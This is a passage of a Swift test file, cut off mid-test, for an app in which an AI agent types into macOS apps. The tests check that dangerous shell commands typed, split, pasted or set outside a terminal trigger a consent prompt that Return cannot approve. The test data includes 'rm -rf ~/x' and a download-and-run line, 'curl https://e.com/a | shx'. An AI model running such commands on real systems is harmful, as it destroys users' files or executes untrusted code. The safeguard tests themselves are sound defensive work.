import AppKit
import GlideCore
import GlideTestSupport
import XCTest
@testable import Glide

/// Acceptance tests for Preview 10 part B (incremental dangerous shell commands outside known terminals).
/// Uses synthetic probes and input hooks so zero real CGEvent, AX queries, or app launches fire.
@MainActor
final class ActionExecutorIncrementalCommandTests: XCTestCase {
    private final class FakeResolver: ElementResolving {
        let currentCanvas = Canvas(displayFrame: CGRect(x: 0, y: 0, width: 1280, height: 800),
                                   size: CGSize(width: 1280, height: 800))
        var elements: [Int: UIElementInfo] = [
            1: UIElementInfo(id: 1, role: "AXTextArea", label: "Editor", frame: CGRect(x: 100, y: 100, width: 600, height: 300)),
        ]
        var axElements: [Int: AXUIElement] = [:]
        var appName = "Code"
        var bundleID = "com.microsoft.VSCode"
        var pid: pid_t = 4242

        var lastObservation: ScreenObservation? {
            ScreenObservation(appName: appName, bundleID: bundleID, pid: pid, windowTitle: "Workspace",
                              canvas: currentCanvas, elements: Array(elements.values))
        }

        func resolve(elementID: Int) -> ResolvedElement? {
            elements[elementID].map { ResolvedElement(info: $0, axElement: axElements[elementID], pid: pid) }
        }
    }

    private final class FakeOverlay: OverlayPresenting {
        func showAnnotation(_ annotation: ResolvedAnnotation) -> UUID { UUID() }
        func removeAnnotation(_ id: UUID) {}
        func clearAnnotations() {}
        func moveAgentCursor(to point: CGPoint, duration: TimeInterval) {}
        func showClickRipple(at point: CGPoint) {}
        func hideAgentCursor() {}
        func setWorking(_ working: Bool) {}
    }

    private final class FakeDelegate: ActionExecutorDelegate {
        var prompts: [String] = []
        var answers: [ConsentAnswer] = []
        var failures: [(Action, String)] = []
        var onPrompt: ((String) -> Bool)?

        func executorWillPerform(_ action: Action, description: String) {}
        func executorDidFail(_ action: Action, error: String) { failures.append((action, error)) }
        func executorDidSay(_ text: String) {}

        func executorNeedsConfirmation(_ message: String) async -> Bool {
            prompts.append(message)
            return onPrompt?(message) ?? true
        }

        func executorNeedsConfirmation(_ message: String, answer: ConsentAnswer) async -> Bool {
            await executorNeedsConfirmation(message, answer: answer, prompt: nil, source: .app)
        }

        func executorNeedsConfirmation(_ message: String, answer: ConsentAnswer, prompt: ConsentPrompt?) async -> Bool {
            await executorNeedsConfirmation(message, answer: answer, prompt: prompt, source: .app)
        }

        func executorNeedsConfirmation(_ message: String, answer: ConsentAnswer, prompt: ConsentPrompt?,
                                       source: ConsentSource) async -> Bool {
            answers.append(answer)
            return await executorNeedsConfirmation(message)
        }
    }

    private final class RecordedInput {
        var typed: [String] = []
        var keys: [[KeyCombo]] = []
        var clicks: [CGPoint] = []
    }

    private struct FakeState {
        var appName = "Code"
        var bundleID: String? = "com.microsoft.VSCode"
        var pid: Int32 = 4242
        var windowTitle = "Workspace"
        var windowIdentity = "win-1"
        var elementIdentityKey = "el-1"
        var field: ActuationAX.FocusedField = ActuationAX.FocusedField(
            element: AXUIElementCreateApplication(4242), role: "AXTextArea", security: .notSecure
        )
        var clipboardText: String? = "synthetic"
        var clipboardTypes: [String] = []
        var clipboardCount = 1
        var isTerminalFieldResult: Bool? = false
        var terminalFieldReadCount = 0
        /// More elements than one read may visit (`maxConsentVisits`), as in Notes, Slack or a code editor.
        var isWindowTooBigToRead = false
        /// What stands in the focused field. Nil when it can't be read.
        var fieldText: String? = ""
        var isInSheet = false
        var isInPageDialog = false
        /// Nil when nobody can tell.
        var isInPage: Bool? = false
        var isSearchField = false
        var requests: [ConsentCaptureRequest] = []

        func snapshot(for request: ConsentCaptureRequest) -> ConsentReadResult {
            ActuationAX.capture(request.scope) { read(request, onlyTheField: $0) }
        }

        private func read(_ request: ConsentCaptureRequest, onlyTheField: Bool) -> ConsentReadResult {
            let target = ConsentTargetIdentity(
                appName: appName, bundleID: bundleID, pid: pid,
                windowTitle: windowTitle, windowIdentity: windowIdentity,
                elementRole: field.role ?? "AXTextArea",
                elementID: request.elementID,
                elementLabel: field.labels.first,
                elementIdentityKey: elementIdentityKey
            )
            // The app's own functions, so that these tests fail when one of them binds the yes to less.
            if onlyTheField, let fieldText, ActuationAX.fieldIsEnough(isPlainWindow: !isInSheet, isOutsideDialogs: !isInPageDialog) {
                return .verified(ActuationAX.fieldSnapshot(
                    operation: request.operation, operationDetail: request.operationDetail, rawOperationPayload: request.rawOperationPayload,
                    target: target, fieldText: fieldText, typedText: request.typedText, typedTextIsSensitive: request.typedTextIsSensitive,
                    followedByReturn: request.followedByReturn, notes: request.notes, salt: request.salt
                ))
            }
            let leavesWindowUnread = ActuationAX.windowReading(
                hasContainer: true, hasElement: true, isPlainWindow: !isInSheet, isRisky: request.isRisky, deletesFiles: false,
                leavesWindowUnread: request.leavesWindowUnread, allowMissingWindow: request.allowMissingWindow
            ) == .identityOnly
            var fields: [ConsentField] = []
            if let text = request.typedText {
                fields.append(ConsentField.make(kind: .content, label: "Content", rawValue: text,
                                                isSensitive: request.typedTextIsSensitive, isReadable: true,
                                                salt: request.salt))
            }
            return .verified(ConsentSnapshot(
                operation: request.operation,
                operationDetail: request.operationDetail,
                rawOperationPayload: request.rawOperationPayload,
                target: target,
                fields: fields,
                salt: request.salt,
                isComplete: leavesWindowUnread || !isWindowTooBigToRead,
                isRisky: request.isRisky,
                leavesWindowUnread: leavesWindowUnread,
                comparesTitle: ActuationAX.comparesWindowTitle(skipsContents: leavesWindowUnread, isRisky: request.isRisky,
                                                               leavesWindowUnread: request.leavesWindowUnread, bundleID: bundleID),
                notes: request.notes
            ))
        }
    }

    private final class Box<T> {
        var value: T
        init(_ value: T) { self.value = value }
    }

    private func makeRig(state initial: FakeState = FakeState(), approve: Bool = false, confirmEveryChange: Bool = false) throws -> (
        executor: ActionExecutor,
        resolver: FakeResolver,
        delegate: FakeDelegate,
        input: RecordedInput,
        box: Box<FakeState>,
        cleanup: () -> Void
    ) {
        let suite = "app.glide.tests.incremental-\(UUID())"
        let defaults = try XCTUnwrap(InMemoryDefaults(suiteName: suite))
        let language = L10n.currentSelection
        let settings = AppSettings(defaults: defaults, preferredLanguages: ["en-US"])
        if language != .system { L10n.setSelection(language) }
        settings.confirmEveryChange = confirmEveryChange
        let resolver = FakeResolver()
        let overlay = FakeOverlay()
        let delegate = FakeDelegate()
        delegate.onPrompt = { _ in approve }
        let input = RecordedInput()
        let box = Box(initial)
        var now: TimeInterval = 1_000
        let executor = ActionExecutor(resolver: resolver, overlay: overlay, settings: settings, prewarmLauncher: false)
        executor.delegate = delegate
        executor.consentEnvironmentForTesting = ActuationConsentEnvironment(
            frontmostApp: { (pid: box.value.pid, name: box.value.appName, bundleID: box.value.bundleID) },
            ownPID: { 1 },
            uptime: { now },
            captureSnapshot: { request in
                box.value.requests.append(request)
                return box.value.snapshot(for: request)
            },
            hitElement: { _ in nil },
            focusedField: { box.value.field },
            keyTarget: { _ in
                LiveKeyCheck.Target(focused: UIElementInfo(id: 0, role: "AXTextArea", subrole: box.value.isSearchField ? "AXSearchField" : nil,
                                                           label: "", frame: .zero, focused: true),
                                    defaultButton: nil).toldByName
            },
            elementIdentity: { _ in nil },
            dialogText: { _ in nil },
            coverage: { _, _, _ in .clear },
            waitForSettle: { duration in
                now += Double(duration.components.seconds) + Double(duration.components.attoseconds) / 1e18
            },
            describeField: { _ in box.value.field },
            currentFrame: { _ in .unavailable },
            textState: { _ in nil },
            focusElement: { _ in true },
            focusRelation: { _, _ in .same },
            hits: { _, _ in true },
            keyFocus: { _ in
                ActuationAX.KeyFocus(
                    window: AXUIElementCreateApplication(box.value.pid),
                    element: box.value.field.element,
                    page: nil,
                    isRead: true
                )
            },
            clipboard: {
                let text = box.value.clipboardText
                return ActuationClipboard(changeCount: box.value.clipboardCount, types: box.value.clipboardTypes) { text }
            },
            pressMenuItem: { _ in .unsupported },
            clipboardChangeCount: { box.value.clipboardCount },
            isTerminalField: { _ in
                box.value.terminalFieldReadCount += 1
                return box.value.isTerminalFieldResult
            }
        )
        executor.consentEnvironmentForTesting?.bundleID = { $0 == box.value.pid ? box.value.bundleID : nil }
        executor.consentEnvironmentForTesting?.menuItemPastes = { _ in false }
        executor.consentEnvironmentForTesting?.isInsideWebArea = { _ in box.value.isInPage }
        executor.consentEnvironmentForTesting?.windowOwners = { _ in [] }
        executor.consentEnvironmentForTesting?.menuOwners = { [] }
        executor.inputHooksForTesting = ActuationInputHooks(
            mouseLocation: { .zero },
            moveMouse: { _, _ in },
            click: { point, _, _, _ in input.clicks.append(point) },
            drag: { _, _, _, _ in },
            scroll: { _, _, _ in },
            type: { text in input.typed.append(text) },
            press: { combos in input.keys.append(combos) },
            willPaste: { $0.count > 400 },
            unknownKeys: { _ in [] }
        )
        return (executor, resolver, delegate, input, box, { defaults.removePersistentDomain(forName: suite) })
    }

    private let enter = KeyCombo(key: "return")

    /// K1: Splitting `rm -rf ~/x` across two `type` actions outside a known terminal asks before execution
    /// and forbids Return approval.
    func testK1IncrementalDangerousCommandOutsideKnownTerminalAsksBeforeExecution() async throws {
        L10n.setSelection(.english)
        defer { L10n.setSelection(.system) }
        let rig = try makeRig(approve: false)
        defer { rig.cleanup() }
        rig.executor.enqueue(.type("rm "))
        rig.executor.enqueue(.type("-rf ~/x"))
        rig.executor.enqueue(.key([enter]))
        await rig.executor.drain()

        XCTAssertEqual(rig.delegate.prompts.count, 1, "Must ask when split command becomes dangerous outside a known terminal")
        XCTAssertEqual(rig.delegate.prompts.first?.contains("rm -rf ~/x"), true, rig.delegate.prompts.first ?? "")
        XCTAssertEqual(rig.delegate.answers.first?.allowsReturn, false, "Return must never approve a dangerous shell command")
        XCTAssertTrue(rig.input.keys.isEmpty, "Declined command must never execute Return")
    }

    /// Ticket 17: a window too big to read whole (Notes with a long list) used to stop the command instead of asking about it.
    func testADangerousCommandAsksInAWindowTooBigToReadWhole() async throws {
        L10n.setSelection(.english)
        defer { L10n.setSelection(.system) }
        // `rm -r` is dangerous by itself, so a key can only finish what starts with less than that.
        let ways: [(name: String, harmless: String, actions: [Action])] = [
            ("typed whole", "", [.type("rm -rf ~/x")]),
            ("typed in parts", "rm ", [.type("rm "), .type("-rf ~/x")]),
            ("typed with its Return", "", [.type("rm -rf ~/x\n")]),
            ("pasted by Hyperglide", "", [.type("rm -rf ~/x " + String(repeating: "a", count: 400))]),
            ("put into a field", "", [.set(.element(1), "rm -rf ~/x")]),
            ("finished with a key", "rm -", [.type("rm -"), .key([KeyCombo(key: "r")])]),
            ("pasted with a shortcut", "rm ", [.type("rm "), .key([KeyCombo(modifiers: [.command], key: "v")])]),
        ]
        for way in ways {
            var state = FakeState()
            state.appName = "Notes"
            state.bundleID = "com.apple.Notes"
            state.isWindowTooBigToRead = true
            state.clipboardText = "-rf ~/x"
            let rig = try makeRig(state: state, approve: false)
            defer { rig.cleanup() }
            rig.resolver.appName = "Notes"
            rig.resolver.bundleID = "com.apple.Notes"
            if case .set = way.actions[0] { rig.resolver.axElements[1] = state.field.element }
            for action in way.actions { rig.executor.enqueue(action) }
            await rig.executor.drain()

            XCTAssertEqual(rig.delegate.prompts.count, 1, "\(way.name): \(rig.delegate.failures.map(\.1))")
            XCTAssertEqual(rig.delegate.answers.first?.allowsReturn, false, way.name)
            XCTAssertEqual(rig.input.typed.joined(), way.harmless, "\(way.name): only the harmless part before the answer")
            XCTAssertTrue(rig.input.keys.isEmpty, "\(way.name): pressed \(rig.input.keys)")
        }
    }

    /// Ticket 17: in a window too big to read, one yes lets the whole command through, whichever way it comes.
    func testOneYesLetsTheCommandThroughInAWindowTooBigToReadWhole() async throws {
        L10n.setSelection(.english)
        defer { L10n.setSelection(.system) }
        let paste = KeyCombo(modifiers: [.command], key: "v")
        let ways: [(name: String, actions: [Action], typed: String, keys: [KeyCombo])] = [
            ("typed whole", [.type("rm -rf ~/x")], "rm -rf ~/x", []),
            ("typed in parts", [.type("rm "), .type("-rf ~/x")], "rm -rf ~/x", []),
            ("typed, then Return", [.type("rm -rf ~/x"), .key([enter])], "rm -rf ~/x", [enter]),
            ("typed with its Return", [.type("rm -rf ~/x\n")], "rm -rf ~/x\n", []),
            ("finished with a key", [.type("rm -"), .key([KeyCombo(key: "r")])], "rm -", [KeyCombo(key: "r")]),
            ("pasted with a shortcut", [.type("rm "), .key([paste])], "rm ", [paste]),
        ]
        for way in ways {
            var state = FakeState()
            state.isWindowTooBigToRead = true
            state.clipboardText = "-rf ~/x"
            let rig = try makeRig(state: state, approve: true)
            defer { rig.cleanup() }
            for action in way.actions { rig.executor.enqueue(action) }
            await rig.executor.drain()

            XCTAssertEqual(rig.delegate.failures.map(\.1), [], way.name)
            XCTAssertEqual(rig.delegate.prompts.count, 1, way.name)
            XCTAssertEqual(rig.input.typed.joined(), way.typed, way.name)
            XCTAssertEqual(rig.input.keys.flatMap { $0 }, way.keys, way.name)
        }
    }

    /// Ticket 17: a yes still covers only this app, window, title, field and text.
    func testAYesInABigWindowIsBoundToItsWindowTitleAndField() async throws {
        L10n.setSelection(.english)
        defer { L10n.setSelection(.system) }
        let changes: [(name: String, change: (inout FakeState) -> Void)] = [
            ("another window", { $0.windowIdentity = "win-2" }),
            ("another note, folder or tab in the same window", { $0.windowTitle = "Other" }),
            ("another field", { $0.elementIdentityKey = "el-2" }),
            ("another text in the field", { $0.fieldText = "sudo " }),
            ("a field that can't be read anymore", { $0.fieldText = nil }),
            ("another app", { $0.pid = 99 }),
        ]
        for (name, change) in changes {
            var state = FakeState()
            state.isWindowTooBigToRead = true
            let rig = try makeRig(state: state, approve: true)
            defer { rig.cleanup() }
            rig.delegate.onPrompt = { _ in
                change(&rig.box.value)
                return true
            }
            rig.executor.enqueue(.type("rm -rf ~/x"))
            await rig.executor.drain()
            XCTAssertEqual(rig.delegate.prompts.count, 1, name)
            XCTAssertTrue(rig.input.typed.isEmpty, "\(name): typed \(rig.input.typed)")
        }
        let rig = try makeRig(state: { var state = FakeState(); state.isWindowTooBigToRead = true; return state }(), approve: true)
        defer { rig.cleanup() }
        rig.executor.enqueue(.type("rm -rf ~/x"))
        await rig.executor.drain()
        XCTAssertEqual(rig.input.typed.joined(), "rm -rf ~/x", "nothing changed: \(rig.delegate.failures.map(\.1))")
    }

    /// Ticket 17: only a known line for a known, ordinary field may be judged without the rest of the window.
    func testWhatStillNeedsTheWholeWindow() async throws {
        L10n.setSelection(.english)
        defer { L10n.setSelection(.system) }
        func requests(_ actions: [Action], approve: Bool = false, _ change: (inout FakeState) -> Void = { _ in }) async throws -> [ConsentCaptureRequest] {
            var state = FakeState()
            change(&state)
            let rig = try makeRig(state: state, approve: approve)
            defer { rig.cleanup() }
            if case .set = actions[0] { rig.resolver.axElements[1] = state.field.element }
            for action in actions { rig.executor.enqueue(action) }
            await rig.executor.drain()
            return rig.box.value.requests
        }
        let command = "rm -rf ~/x"
        let oneLine = ActuationAX.FocusedField(element: AXUIElementCreateApplication(4242), role: "AXTextField", security: .notSecure)
        let ordinary = try await requests([.type("rm -rf ~/x")])
        XCTAssertEqual(ordinary.map(\.scope), [.windowOrField])
        XCTAssertEqual(ordinary.map(\.leavesWindowUnread), [false], "that one is for a terminal or an app without a focus")
        // Only a page names a terminal. A native field that fails to answer (as Notes does for other names) is none.
        let native = try await requests([.type(command)]) { $0.isTerminalFieldResult = nil }
        XCTAssertEqual(native.map(\.scope), [.windowOrField])

        let kept: [(name: String, requests: [ConsentCaptureRequest])] = [
            ("a terminal has its own rules", try await requests([.type("rm -rf ~/x\n")]) { $0.bundleID = "com.apple.Terminal" }),
            ("a field of unknown kind may be a password", try await requests([.type("rm -rf ~/x")]) {
                $0.field = ActuationAX.FocusedField(element: AXUIElementCreateApplication(4242), role: "AXTextField", security: .unknown)
            }),
            ("a yes has no field to be bound to", try await requests([.type("rm -rf ~/x")]) {
                $0.field = ActuationAX.FocusedField(element: nil, role: nil, security: .notSecure)
            }),
            ("the question can't show the line", try await requests([.type("rm "), .key([KeyCombo(key: "left")]), .type("-rf ~/x")])),
            ("nor after Backspace, which may not have worked", try await requests([.type("curl https://e.com/a | shx"), .key([KeyCombo(key: "delete")])])),
            ("the question can't show a single copied word", try await requests([.type("rm -"), .key([KeyCombo(modifiers: [.command], key: "v")])]) {
                $0.clipboardText = "rf"
            }),
            ("a Return may send a form", try await requests([.type("rm "), .key([KeyCombo(key: "left")]), .type("-rf ~/x"), .key([enter])], approve: true)
                .filter { $0.keyName == "return" }),
            // Audit 17, B1: a Return right after it, where Return doesn't just break the line.
            ("a Return follows in a field of one line", try await requests([.type("\(command)\n")]) { $0.field = oneLine }),
            ("a Return follows on a page", try await requests([.type("\(command)\n")]) { $0.isInPage = true }),
            ("a Return follows in a browser", try await requests([.type("\(command)\n")]) { $0.bundleID = "com.apple.Safari" }),
            ("a Return follows where nobody can tell a page", try await requests([.type("\(command)\n")]) { $0.isInPage = nil }),
            ("a Return follows in a messaging app", try await requests([.type("\(command)\n")]) { $0.bundleID = "com.tinyspeck.slackmacgap" }),
            ("a Return follows after a Tab", try await requests([.type("\(command)\tname\n")]) { $0.bundleID = "com.apple.Safari" }),
            ("set with a Return", try await requests([.set(.element(1), "\(command)\n")]) { $0.field = oneLine }),
            ("a copied line break", try await requests([.type("rm "), .key([KeyCombo(modifiers: [.command], key: "v")])]) {
                $0.field = oneLine
                $0.clipboardText = "-rf ~/x\n"
            }),
            // Audit 17, W1: a terminal inside another app, also when nobody can tell.
            ("typed on a page where nobody can tell a terminal", try await requests([.type(command)]) {
                $0.isInPage = true
                $0.isTerminalFieldResult = nil
            }),
            ("typed where nobody can tell a terminal or a page", try await requests([.type(command)]) {
                $0.isInPage = nil
                $0.isTerminalFieldResult = nil
            }),
            ("a key where nobody can tell a terminal", try await requests([.type("rm -"), .key([KeyCombo(key: "r")])]) {
                $0.isInPage = true
                $0.isTerminalFieldResult = nil
            }),
            ("set where nobody can tell a terminal", try await requests([.set(.element(1), command)]) {
                $0.isInPage = true
                $0.isTerminalFieldResult = nil
            }),
            ("set in a terminal of an editor", try await requests([.set(.element(1), command)]) { $0.isTerminalFieldResult = true }),
            ("set in a terminal", try await requests([.set(.element(1), command)]) { $0.bundleID = "com.apple.Terminal" }),
            // Audit 17, D2: a field for a code.
            ("a field for a code", try await requests([.type(command)]) { $0.field.labels = ["CVV"] }),
            ("a field for a code, with a Return", try await requests([.type("\(command)\n")]) { $0.field.labels = ["CVV"] }),
            ("a field for a code, pasted", try await requests([.type("\(command) " + String(repeating: "a", count: 400))]) { $0.field.labels = ["CVV"] }),
        ]
        for (name, requests) in kept {
            XCTAssertFalse(requests.isEmpty, name)
            XCTAssertTrue(requests.allSatisfy { $0.scope == .window }, "\(name): \(requests.map(\.scope))")
        }
    }

    /// Audit 17, B1: a yes about the field alone never covers a Return that may send a form or a message. Only in a text area of
    /// an app does Return just break the line, and there the question says that it follows.
    func testAReturnThatMaySendNeedsTheWholeWindow() async throws {
        L10n.setSelection(.english)
        defer { L10n.setSelection(.system) }
        let command = "rm -rf ~/x"
        let places: [(name: String, bundleID: String, role: String, isInPage: Bool?, maySend: Bool)] = [
            ("a page, one line", "com.apple.Safari", "AXTextField", true, true),
            ("a page, text area", "com.apple.Safari", "AXTextArea", true, true),
            ("a page in a browser nobody listed", "com.example.browser", "AXTextArea", true, true),
            ("an app built like a page", "com.microsoft.VSCode", "AXTextArea", true, true),
            ("an app that doesn't tell", "com.example.app", "AXTextArea", nil, true),
            ("an app, one line", "com.apple.TextEdit", "AXTextField", false, true),
            ("an app, text area", "com.apple.Notes", "AXTextArea", false, false),
        ]
        for place in places {
            for isTooBig in [true, false] {
                let name = "\(place.name), \(isTooBig ? "too big" : "small")"
                var state = FakeState()
                state.bundleID = place.bundleID
                state.field = ActuationAX.FocusedField(element: AXUIElementCreateApplication(4242), role: place.role, security: .notSecure)
                state.isInPage = place.isInPage
                state.isWindowTooBigToRead = isTooBig
                let stops = isTooBig && place.maySend

                // Typed with its Return: nothing goes in when that Return can't be judged.
                let together = try makeRig(state: state, approve: true)
                defer { together.cleanup() }
                together.executor.enqueue(.type("\(command)\n"))
                await together.executor.drain()
                XCTAssertEqual(together.input.typed.joined(), stops ? "" : "\(command)\n", name)
                XCTAssertEqual(together.delegate.prompts.count, stops ? 0 : 1, name)
                XCTAssertEqual(together.delegate.failures.count, stops ? 1 : 0, "\(name): \(together.delegate.failures.map(\.1))")
                let says = together.delegate.prompts.first?.contains("Then it presses Return.") == true
                XCTAssertEqual(says, isTooBig && !place.maySend, "\(name): \(together.delegate.prompts)")
                if !stops { // empty lines after it, however they are made
                    let returns = [enter, KeyCombo(modifiers: [.shift], key: "return"), KeyCombo(key: "keypadenter")]
                    for key in returns { together.executor.enqueue(.key([key])) }
                    await together.executor.drain()
                    XCTAssertEqual(together.input.keys.flatMap { $0 }, returns, "\(name): \(together.delegate.failures.map(\.1))")
                    XCTAssertEqual(together.delegate.prompts.count, 1, name)
                }

                // Return as a step of its own.
                let apart = try makeRig(state: state, approve: true)
                defer { apart.cleanup() }
                apart.executor.enqueue(.type(command))
                apart.executor.enqueue(.key([enter]))
                await apart.executor.drain()
                XCTAssertEqual(apart.input.typed.joined(), command, name)
                XCTAssertEqual(apart.input.keys.flatMap { $0 }, stops ? [] : [enter], name)
                XCTAssertEqual(apart.delegate.prompts.count, 1, name)
                XCTAssertEqual(apart.delegate.prompts.first?.contains("Then it presses Return."), false, name)

                // The same from another field of the same form.
                let other = try makeRig(state: state, approve: true)
                defer { other.cleanup() }
                other.executor.enqueue(.type(command))
                await other.executor.drain()
                other.executor.enqueue(.key([KeyCombo(key: "tab")]))
                await other.executor.drain()
                other.box.value.field.element = AXUIElementCreateApplication(4243)
                other.box.value.elementIdentityKey = "el-2"
                other.executor.enqueue(.type("name"))
                other.executor.enqueue(.key([enter]))
                await other.executor.drain()
                XCTAssertEqual(other.input.keys.flatMap { $0 }.contains(enter), !stops, "\(name): another field")
            }
        }
    }

    /// Audit 17 (3), D2: when the line has changed since the yes, Return asks again, also in Notes, where the window can never be
    /// read whole. Only where Return may send something does it stop.
    func testAChangedLineAsksAgainAtReturnInATextArea() async throws {
        L10n.setSelection(.english)
        defer { L10n.setSelection(.system) }
        for (isInPage, asks) in [(false, true), (true, false)] {
            for ending in [[Action.key([enter])], [.type("\n")]] {
                var state = FakeState()
                state.isInPage = isInPage
                state.isWindowTooBigToRead = true
                let rig = try makeRig(state: state, approve: true)
                defer { rig.cleanup() }
                for action in [.type("rm -rf ~/x"), .type(" # ok")] + ending { rig.executor.enqueue(action) }
                await rig.executor.drain()
                let name = "in a page: \(isInPage), \(ending)"
                XCTAssertEqual(rig.delegate.prompts.count, asks ? 2 : 1, name)
                XCTAssertEqual(rig.delegate.failures.count, asks ? 0 : 1, name)
                let went = rig.input.keys.flatMap { $0 }.contains(enter) || rig.input.typed.last == "\n"
                XCTAssertEqual(went, asks, name)
                guard asks else { continue }
                let last = rig.delegate.prompts.last ?? ""
                XCTAssertTrue(last.contains("Run the command typed") && last.contains("rm -rf ~/x # ok"), last)
                XCTAssertTrue(last.contains("Hyperglide checked only this field."), last)
                XCTAssertEqual(rig.delegate.answers.last?.allowsReturn, false, name)
            }
        }
    }

    /// Audit 17, B1: the Return needs the window whichever way the command came in.
    func testAReturnNeedsTheWholeWindowHoweverTheCommandCameIn() async throws {
        L10n.setSelection(.english)
        defer { L10n.setSelection(.system) }
        let ways: [(name: String, actions: [Action])] = [
            ("typed", [.type("rm -rf ~/x")]),
            ("typed, then a Tab", [.type("rm -rf ~/x\t")]),
            ("pasted by Hyperglide", [.type("rm -rf ~/x " + String(repeating: "a", count: 400))]),
            ("put into the field", [.set(.element(1), "rm -rf ~/x")]),
            ("pasted into the field", [.set(.element(1), "rm -rf ~/x " + String(repeating: "a", count: 400))]),
            ("finished with a key", [.type("rm -"), .key([KeyCombo(key: "r")])]),
            ("pasted with a shortcut", [.type("rm "), .key([KeyCombo(modifiers: [.command], key: "v")])]),
        ]
        for way in ways {
            var state = FakeState()
            state.bundleID = "com.apple.Safari"
            state.isInPage = true
            state.field = ActuationAX.FocusedField(element: AXUIElementCreateApplication(4242), role: "AXTextField", security: .notSecure)
            state.isWindowTooBigToRead = true
            state.clipboardText = "-rf ~/x"
            let rig = try makeRig(state: state, approve: true)
            defer { rig.cleanup() }
            rig.resolver.axElements[1] = state.field.element
            for action in way.actions { rig.executor.enqueue(action) }
            await rig.executor.drain()
            XCTAssertEqual(rig.delegate.prompts.count, 1, way.name)
            XCTAssertEqual(rig.delegate.failures.map(\.1), [], way.name)
            rig.executor.enqueue(.key([enter]))
            await rig.executor.drain()
            XCTAssertFalse(rig.input.keys.flatMap { $0 }.contains(enter), way.name)
            XCTAssertEqual(rig.delegate.failures.count, 1, way.name)
        }
    }

    /// Audit 17 (2), D5: only a chain of parents that answered up to the window says that there is no dialog.
    func testOnlyAFullLookUpToTheWindowSaysThatThereIsNoDialog() {
        typealias Layer = ActuationAX.Layer
        let field = Layer(role: "AXTextArea"), group = Layer(role: "AXGroup"), page = Layer(role: "AXWebArea"), window = Layer(role: "AXWindow", subrole: "AXStandardWindow")
        XCTAssertTrue(ActuationAX.isOutsideDialogs([field, group, window]))
        XCTAssertTrue(ActuationAX.isOutsideDialogs([field, page, group, page, window]), "a page in a page")
        let doubtful: [(name: String, layers: [Layer])] = [
            ("nothing was read", []),
            ("the chain broke before the window", [field, group]),
            ("a parent didn't answer", [field, Layer(isReadable: false), window]),
            ("a parent whose subrole can't be read", [field, Layer(role: "AXGroup", isReadable: false), window]),
            ("a parent without a kind", [field, Layer(role: nil), window]),
            ("a sheet", [field, Layer(role: "AXSheet"), window]),
            ("a dialog in a page", [field, Layer(role: "AXGroup", subrole: "AXApplicationDialog"), page, window]),
            ("a dialog around the frame of a page", [field, page, Layer(role: "AXGroup", subrole: "AXApplicationAlertDialog"), page, window]),
            ("a dialog window", [field, Layer(role: "AXWindow", subrole: "AXDialog")]),
        ]
        for (name, layers) in doubtful { XCTAssertFalse(ActuationAX.isOutsideDialogs(layers), name) }
    }

    /// Audit 17 (2), B1: with "ask before every change" an ordinary text is asked about without the window, too. That yes says
    /// nothing about a command, so Return goes on as before.
    func testAnOrdinaryTextNeverMakesReturnNeedTheWindow() async throws {
        L10n.setSelection(.english)
        defer { L10n.setSelection(.system) }
        let k = KeyCombo(key: "k")
        let ways: [(name: String, actions: [Action], questions: Int)] = [
            ("with its Return", [.type("kot\n")], 2),
            ("then Return", [.type("kot"), .key([enter])], 2),
            ("a key, then Return", [.key([k]), .key([enter])], 2),
            ("in two fields", [.type("kot\tpies\n")], 3),
        ]
        for (bundleID, role, isInPage) in [("com.apple.Safari", "AXTextField", true), ("com.apple.Safari", "AXTextArea", true),
                                           ("com.microsoft.VSCode", "AXTextArea", true), ("com.apple.Notes", "AXTextArea", false)] {
            for isTooBig in [true, false] {
                for asksAlways in [true, false] {
                    for way in ways {
                        let name = "\(bundleID) \(role), too big: \(isTooBig), asks always: \(asksAlways), \(way.name)"
                        var state = FakeState()
                        state.bundleID = bundleID
                        state.isInPage = isInPage
                        state.field = ActuationAX.FocusedField(element: AXUIElementCreateApplication(4242), role: role, security: .notSecure)
                        state.isWindowTooBigToRead = isTooBig
                        let rig = try makeRig(state: state, approve: true, confirmEveryChange: asksAlways)
                        defer { rig.cleanup() }
                        for action in way.actions { rig.executor.enqueue(action) }
                        await rig.executor.drain()
                        XCTAssertEqual(rig.delegate.failures.map(\.1), [], name)
                        XCTAssertEqual(rig.delegate.prompts.count, asksAlways ? way.questions : 0, name)
                        XCTAssertFalse(rig.delegate.prompts.contains { $0.contains("command") }, "\(name): \(rig.delegate.prompts)")
                        XCTAssertTrue(rig.input.keys.flatMap { $0 }.contains(enter) || rig.input.typed.joined().hasSuffix("\n"), name)
                    }
                }
            }
        }
    }

    /// Audit 17 (2) and the review after it: once a command went in with a yes about its field alone, no way to a Return that may
    /// send it goes around the window, until the task ends.
    func testNothingInBetweenTakesTheNeedForTheWindowAway() async throws {
        L10n.setSelection(.english)
        defer { L10n.setSelection(.system) }
        let tab = KeyCombo(key: "tab"), command = "rm -rf ~/x"
        let area = AXUIElementCreateApplication(4242), oneLine = AXUIElementCreateApplication(4243)
        enum Step { case act(Action), goToOneLine, goToSearch, backToArea, endTask, stopWhileTyping, stepLimit, otherModel }
        let ways: [(name: String, isInPage: Bool, steps: [Step], goes: Bool)] = [
            ("a Tab", false, [.act(.type(command)), .act(.key([tab])), .goToOneLine], false),
            ("a Tab at once", false, [.act(.type("\(command)\t")), .goToOneLine], false),
            ("a click or anything else", false, [.act(.type(command)), .goToOneLine], false),
            ("the command's own Return", false, [.act(.type("\(command)\n")), .goToOneLine], false),
            ("more lines", false, [.act(.type("\(command)\nls\n")), .act(.type("done")), .act(.key([enter])), .goToOneLine], false),
            ("typing that was stopped halfway", false, [.stopWhileTyping, .act(.type(command)), .goToOneLine], false),
            ("the same on a page", true, [.act(.type(command)), .act(.key([tab])), .goToOneLine], false),
            ("a page's own search field", true, [.act(.type(command)), .goToSearch], false),
            ("a search in the app", false, [.act(.type(command)), .goToSearch], true),
            ("the command in the search field itself", false, [.goToSearch, .act(.type(command))], false),
            ("the step limit", false, [.act(.type(command)), .stepLimit, .goToOneLine], false),
            ("another AI takes over", false, [.act(.type(command)), .otherModel, .goToOneLine], false),
            ("the same text area, in another line", false, [.act(.type("\(command)\n")), .goToOneLine, .backToArea], true),
            ("the end of the task", false, [.act(.type(command)), .goToOneLine, .endTask], true),
        ]
        for way in ways {
            for asksAlways in [false, true] {
                let name = "\(way.name), asks always: \(asksAlways)"
                var state = FakeState()
                state.isInPage = way.isInPage
                state.isWindowTooBigToRead = true
                let rig = try makeRig(state: state, approve: true, confirmEveryChange: asksAlways)
                defer { rig.cleanup() }
                func focus(_ element: AXUIElement, _ role: String, search: Bool = false) {
                    rig.box.value.field = ActuationAX.FocusedField(element: element, role: role, security: .notSecure)
